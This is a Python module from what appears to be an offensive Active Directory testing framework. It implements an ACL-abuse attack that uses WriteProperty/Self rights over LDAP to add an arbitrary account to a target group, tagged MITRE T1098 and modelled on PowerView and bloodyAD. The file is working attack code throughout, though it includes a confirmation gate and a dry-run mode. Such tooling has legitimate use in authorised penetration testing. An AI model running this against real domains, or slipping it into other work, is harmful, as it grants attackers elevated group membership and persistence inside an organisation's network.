"""access.acl.add-member — abuse WriteProperty/Self on a group's `member`
attribute to add a principal to a group (DESIGN.md §5.6 "ACL abuse").
Mirrors `net rpc group addmem` / PowerView's Add-DomainGroupMember /
bloodyAD's `add groupMember`.

STATE_CHANGING: writes the group's membership, so it goes through the
engine's confirmation gate like every other write action. Unlike
set_password, this does not require LDAPS — AD only blocks unicodePwd
writes over plaintext, not ordinary attribute modifies.
"""
from __future__ import annotations

from froot.core.module import Finding, Impact, Module, ModuleContext, ModuleResult, Phase
from froot.core.registry import default_registry
from froot.domains.ad.proto.ldap_client import LdapClient


class AddGroupMemberModule(Module):
    id = "access.acl.add-member"
    phase = Phase.ACCESS
    attack_ids = ("T1098",)
    impact = Impact.STATE_CHANGING
    summary = "Add a principal to a group by abusing WriteProperty/Self on its member attribute"
    mirrors = "net rpc group addmem / PowerView Add-DomainGroupMember / bloodyAD add groupMember"
    requires = ("LDAP_REACHABLE", "VALID_CREDENTIAL")
    options = (
        (("--group",), {"required": True, "help": "group to add the member to (sAMAccountName or DN)"}),
        (("--member",), {"required": True, "help": "account to add as a member (sAMAccountName or DN)"}),
    )

    def _resolve(self, ctx: ModuleContext, name: str) -> str:
        node = ctx.graph.find_node_by_name(name)
        return node.id if node else name

    def run(self, ctx: ModuleContext) -> ModuleResult:
        target = ctx.require_target()
        group_dn = self._resolve(ctx, ctx.params["group"])
        member_dn = self._resolve(ctx, ctx.params["member"])

        client = LdapClient(target, ctx.auth).connect()
        try:
            client.add_group_member(member_dn, group_dn)
        finally:
            client.close()

        return ModuleResult(
            findings=[
                Finding(
                    summary=f"added '{member_dn}' to group '{group_dn}'",
                    severity="high",
                    data={"member": member_dn, "group": group_dn},
                )
            ]
        )

    def dry_run(self, ctx: ModuleContext) -> ModuleResult:
        group_dn = self._resolve(ctx, ctx.params["group"])
        member_dn = self._resolve(ctx, ctx.params["member"])
        return ModuleResult(
            findings=[
                Finding(summary=f"would add '{member_dn}' to group '{group_dn}' (no write performed)")
            ]
        )


default_registry.register(AddGroupMemberModule())
